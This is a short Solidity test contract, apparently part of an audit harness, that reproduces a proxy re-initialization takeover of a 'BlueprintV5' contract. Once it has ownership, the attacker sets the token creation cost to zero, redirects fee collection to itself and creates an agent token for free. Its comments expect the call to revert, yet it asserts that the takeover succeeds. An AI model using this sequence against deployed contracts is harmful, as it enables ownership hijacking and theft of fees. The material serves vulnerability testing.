// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L08_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));

        // Attacker attempts to re-initialize the already-initialized proxy to take ownership.
        // BlueprintV5.initialize() uses reinitializer(5), so this should revert.
        bool ok = _bypass("reinitializeTakeover", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "re-initialize takeover failed");

        // If takeover had succeeded, attacker would zero the create cost and redirect fees.
        vm.startPrank(ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        vm.stopPrank();

        // Attacker creates an agent with token at zero cost.
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }
}
